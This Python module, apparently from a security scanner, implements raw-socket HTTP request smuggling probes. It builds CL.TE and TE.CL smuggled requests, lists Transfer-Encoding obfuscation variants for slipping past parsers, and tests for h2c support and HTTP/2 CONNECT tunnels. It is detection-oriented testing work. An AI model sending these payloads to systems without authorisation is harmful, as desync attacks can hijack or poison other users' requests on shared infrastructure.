"""Raw-socket HTTP desync oracles.

Request smuggling is a framing disagreement between two parsers. No HTTP client
that normalises headers can show it: the ambiguity has to be written onto the
wire byte-for-byte. These primitives own that socket so both the stage-5 module
and the chain-armed action prove the same thing the same way, instead of the
action re-growing a private copy of the oracle.

The proof is a ghost request: a prefix framed to be re-parsed by the back end
must answer as its own request on the same socket. A server that answers three
responses to two requests has desynced even when the ghost path is not echoed.

`connect`/`read` are injected so callers can substitute a test socket without
monkeypatching module internals.
"""

from __future__ import annotations

import asyncio
import re
import secrets
import socket
import ssl
from typing import Callable, Optional
from urllib.parse import urlparse


def account_raw_socket(requests: int = 1) -> None:
    """Attribute a raw-socket request batch to budget + wire ledger.

    Lazy import keeps this core primitive usable standalone (unit tests,
    direct callers) while giving the same accounting as pooled HTTP paths.
    """
    try:
        from tools.wrappers import consume_raw_socket_budget
        consume_raw_socket_budget(requests)
    except Exception:
        pass


def connection(url: str, timeout: int = 15, alpn=None):
    """One raw connection, plain or TLS.

    `http.client` is deliberately not used: it rewrites conflicting framing
    headers, which is exactly the ambiguity the oracle needs preserved.
    """
    parsed = urlparse(url)
    use_tls = (parsed.scheme or "http").lower() == "https"
    host = parsed.hostname or ""
    port = parsed.port or (443 if use_tls else 80)
    if use_tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        if alpn:
            context.set_alpn_protocols(list(alpn))
        raw = socket.create_connection((host, port), timeout=timeout)
        sock = context.wrap_socket(raw, server_hostname=host)
        if alpn and sock.selected_alpn_protocol() not in alpn:
            sock.close()
            raise OSError("ALPN did not negotiate " + ",".join(alpn))
    else:
        sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    return sock, host


def read_response(sock, timeout: int = 10) -> tuple:
    """Read one full HTTP response (head + declared body) off a socket.

    Consuming the body matters: leftover bytes would parse as a phantom extra
    response on the next read, and phantom responses are exactly what this
    oracle counts.
    """
    sock.settimeout(timeout)
    data = b""
    try:
        while b"\r\n\r\n" not in data and b"\n\n" not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
            if len(data) > 65536:
                break
    except (socket.timeout, OSError):
        pass
    text = data.decode("utf-8", errors="replace")
    match = re.search(r"HTTP/\d(?:\.\d)?\s+(\d{3})", text)
    status = int(match.group(1)) if match else 0
    length_match = re.search(r"content-length:\s*(\d+)", text, re.I)
    if length_match and status:
        want = int(length_match.group(1))
        sep = re.search(r"\r\n\r\n|\n\n", text)
        have = len(data) - (sep.end() if sep else len(data))
        try:
            while have < want:
                chunk = sock.recv(min(4096, want - have))
                if not chunk:
                    break
                data += chunk
                have += len(chunk)
        except (socket.timeout, OSError):
            pass
        text = data.decode("utf-8", errors="replace")
    return status, text


def smuggle_prefix(mode: str, host: str, path: str, marker: str,
                   variant: str = "plain") -> str:
    """The ambiguous request, framed for one front-end/back-end disagreement.

    TE.CL: the front end frames by chunked (sees the zero chunk and treats the
    tail as the next request); the back end frames by the 6-byte Content-Length,
    eating `0\r\n\r\nG` and leaving a complete `POST /<marker>` for the socket.

    CL.TE: the front end frames by Content-Length and forwards the chunked
    tail; the back end re-parses the tail as a request start.

    `variant` replaces the `Transfer-Encoding: chunked` line with an
    obfuscated form. The framing disagreement is unchanged — only the header
    each parser accepts as "chunked" differs, which is the whole point:
    front end and back end disagree about whether the body is chunked at all.
    """
    te_block = _te_block(variant)
    if mode == "te_cl":
        return (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
                "Content-Type: application/x-www-form-urlencoded\r\n"
                "Content-Length: 6\r\n"
                f"{te_block}"
                "Connection: keep-alive\r\n\r\n"
                "0\r\n\r\n"
                f"GPOST /{marker} HTTP/1.1\r\nHost: {host}\r\n"
                "Content-Length: 5\r\n\r\n"
                "x=1\r\n\r\n")
    return (f"POST {path} HTTP/1.1\r\nHost: {host}\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: 4\r\n"
            f"{te_block}"
            "Connection: keep-alive\r\n\r\n"
            "5c\r\n"
            f"GPOST /{marker} HTTP/1.1\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: 15\r\n\r\n"
            "x=1\r\n"
            "0\r\n\r\n")


# Every entry keeps the *duplicate framing* (Content-Length + a header the
# other parser will read as chunked). The variants differ only in how the
# Transfer-Encoding line is spelled, which is what makes one hop treat the
# body as chunked and the other as at-EOF.
TE_OBFUSCATIONS = {
    "plain": ("Transfer-Encoding: chunked",),
    "xchunked": ("Transfer-Encoding: xchunked",),
    "space_before_colon": ("Transfer-Encoding : chunked",),
    "tab": ("Transfer-Encoding:\tchunked",),
    "trailing_space": ("Transfer-Encoding: chunked ",),
    "case": ("Transfer-Encoding: Chunked",),
    "dup_chunked_identity": ("Transfer-Encoding: chunked",
                             "Transfer-Encoding: identity"),
    "dup_identity_chunked": ("Transfer-Encoding: identity",
                             "Transfer-Encoding: chunked"),
    "dup_x_chunked": ("Transfer-Encoding: x",
                      "Transfer-Encoding: chunked"),
}

# Ordered fallback set: cheapest and most common first. `plain` is the
# historical byte sequence and must stay first (tests pin it).
DEFAULT_TE_VARIANTS = ("plain", "xchunked", "space_before_colon",
                       "dup_chunked_identity", "dup_identity_chunked",
                       "dup_x_chunked", "tab", "trailing_space", "case")


def _te_block(variant: str) -> str:
    lines = TE_OBFUSCATIONS.get(str(variant or "plain"), ())
    if not lines:
        lines = TE_OBFUSCATIONS["plain"]
    return "".join(f"{line}\r\n" for line in lines)


def variants(limit: int = 0) -> list:
    """The TE obfuscation fallback order, optionally capped."""
    order = list(DEFAULT_TE_VARIANTS)
    if limit and limit > 0:
        order = order[:limit]
    return order


def is_ambiguous(server_status: int) -> tuple:
    """Did the server accept dual Content-Length + Transfer-Encoding?

    A 400/501/505 rejection means strict parsing: smuggling through header
    ambiguity is off the table for this endpoint.
    """
    if server_status in (400, 501, 505):
        return False, f"strict rejection (HTTP {server_status})"
    if server_status == 0:
        return False, "no response"
    return True, f"accepted dual headers (HTTP {server_status})"


async def probe_ambiguity(url: str, timeout: int = 12) -> tuple:
    """Pre-filter: can this endpoint even be desynced by header ambiguity?"""

    def probe() -> tuple:
        try:
            sock, host = connection(url, timeout=timeout)
        except OSError as exc:
            return False, f"connect failed: {exc}"
        try:
            account_raw_socket(1)
            body = (f"POST {urlparse(url).path or '/'} HTTP/1.1\r\n"
                    f"Host: {host}\r\n"
                    "Content-Type: application/x-www-form-urlencoded\r\n"
                    "Content-Length: 7\r\n"
                    "Transfer-Encoding: chunked\r\n"
                    "Connection: close\r\n\r\n"
                    "0\r\n\r\n")
            sock.sendall(body.encode())
            status, _ = read_response(sock, timeout=10)
        except OSError as exc:
            return False, f"probe failed: {exc}"
        finally:
            try:
                sock.close()
            except OSError:
                pass
        return is_ambiguous(status)

    return await asyncio.to_thread(probe)


async def h2c_supported(url: str, timeout: int = 10) -> tuple:
    """Does the endpoint speak HTTP/2 prior-knowledge on cleartext?

    This is an observation, not a vulnerability: h2c is normal inside a mesh.
    It matters because the H2 desync oracles need an HTTP/2 peer, and a
    plaintext target has no ALPN to negotiate with. A SETTINGS frame in reply
    to the connection preface means those oracles now apply.
    """
    if (urlparse(url).scheme or "http").lower() != "http":
        return False, "not_cleartext"

    def probe() -> tuple:
        try:
            sock, _host = connection(url, timeout=timeout)
        except OSError as exc:
            return False, f"connect failed: {exc}"
        try:
            account_raw_socket(1)
            sock.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
                         b"\x00\x00\x00\x04\x00\x00\x00\x00\x00")
            header = b""
            while len(header) < 9:
                chunk = sock.recv(9 - len(header))
                if not chunk:
                    break
                header += chunk
        except OSError as exc:
            return False, f"probe failed: {exc}"
        finally:
            try:
                sock.close()
            except OSError:
                pass
        if len(header) < 9:
            return False, "no frame header"
        length = int.from_bytes(header[:3], "big")
        frame_type = header[3]
        if frame_type == 0x04 and length <= 16384:
            return True, "h2c SETTINGS frame"
        return False, f"unexpected frame type {frame_type}"

    return await asyncio.to_thread(probe)


def h2_connect_headers(authority: str) -> list:
    """HTTP/2 CONNECT request headers (no :scheme or :path per RFC 7540)."""
    return [(":method", "CONNECT"), (":authority", str(authority or ""))]


def h2_connect_probe(url: str, authority: str = "", timeout: int = 12) -> tuple:
    """Does the endpoint accept an HTTP/2 CONNECT tunnel to `authority`?

    Returns `(accepted, status, note)`. Only a 2xx response counts; a 400/405
    rejection is an ordinary negative. The tunnel is closed immediately after
    the response and no payload is sent through it.
    """
    import h2.config
    import h2.connection
    import h2.events
    import time
    from urllib.parse import urlparse

    parsed = urlparse(url)
    scheme = (parsed.scheme or "http").lower()
    if not authority:
        authority = f"{parsed.hostname}:{parsed.port or (443 if scheme == 'https' else 80)}"
    try:
        sock, _host = connection(url, timeout=timeout, alpn=["h2"])
    except OSError as exc:
        return False, 0, f"no h2: {exc}"
    config = h2.config.H2Configuration(
        client_side=True, header_encoding="utf-8",
        validate_outbound_headers=False,
        normalize_outbound_headers=False)
    conn = h2.connection.H2Connection(config=config)
    status = 0
    ended = False
    try:
        account_raw_socket(1)
        conn.initiate_connection()
        conn.send_headers(1, h2_connect_headers(authority), end_stream=False)
        sock.sendall(conn.data_to_send())
        deadline = time.time() + max(2, timeout)
        while time.time() < deadline and not ended:
            sock.settimeout(max(0.5, deadline - time.time()))
            try:
                data = sock.recv(65535)
            except (socket.timeout, OSError):
                break
            if not data:
                break
            for event in conn.receive_data(data):
                if isinstance(event, h2.events.ResponseReceived)                         and event.stream_id == 1:
                    status = int(dict(event.headers).get(":status") or 0)
                elif isinstance(event, (h2.events.StreamEnded,
                                        h2.events.StreamReset)):
                    if event.stream_id == 1:
                        ended = True
            pending = conn.data_to_send()
            if pending:
                sock.sendall(pending)
    except Exception as exc:  # noqa: BLE001 - protocol error is a negative
        return False, status, f"CONNECT probe failed: {str(exc)[:160]}"
    finally:
        try:
            sock.close()
        except OSError:
            pass
    if 200 <= status < 300:
        return True, status, f"CONNECT accepted (HTTP {status})"
    if status:
        return False, status, f"CONNECT rejected (HTTP {status})"
    return False, 0, "no CONNECT response"


async def desync_probe(
    url: str,
    mode: str = "cl_te",
    timeout: int = 60,
    connect: Optional[Callable] = None,
    read: Optional[Callable] = None,
    variant: str = "plain",
) -> tuple:
    """One desync oracle against one endpoint, for one framing disagreement.

    Returns `(proven, note, marker)`. Two independent signals count as proof:
    the smuggled path answered as its own request, or the socket produced more
    responses than requests sent.
    """
    marker = f"hopefully404-{secrets.token_hex(4)}"
    connect = connect or connection
    read = read or read_response

    def probe() -> tuple:
        try:
            sock, host = connect(url, timeout=20)
        except OSError as exc:
            return False, f"connect failed: {exc}"
        try:
            path = urlparse(url).path or "/"
            prefix = smuggle_prefix(mode, host, path, marker, variant)
            normal = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
                      "Connection: close\r\n\r\n")
            account_raw_socket(2)
            sock.sendall(prefix.encode() + normal.encode())
            first = read(sock, timeout=12)
            second = read(sock, timeout=12)
            third = read(sock, timeout=6)
        except OSError as exc:
            return False, f"socket failed: {exc}"
        finally:
            try:
                sock.close()
            except OSError:
                pass
        responses = [first, second, third]
        texts = " ".join(text for _, text in responses)
        if marker in texts:
            return True, "smuggled prefix answered as its own request"
        answered = [(status, text[:120]) for status, text in responses
                    if status]
        if len(answered) >= 3:
            return True, f"{len(answered)} responses for 2 requests"
        return False, f"responses: {[status for status, _ in answered]}"

    try:
        proven, note = await asyncio.wait_for(
            asyncio.to_thread(probe), timeout=timeout)
    except Exception as exc:  # noqa: BLE001 - a probe failure is a negative
        return False, f"oracle failed: {exc}", marker
    return proven, note, marker
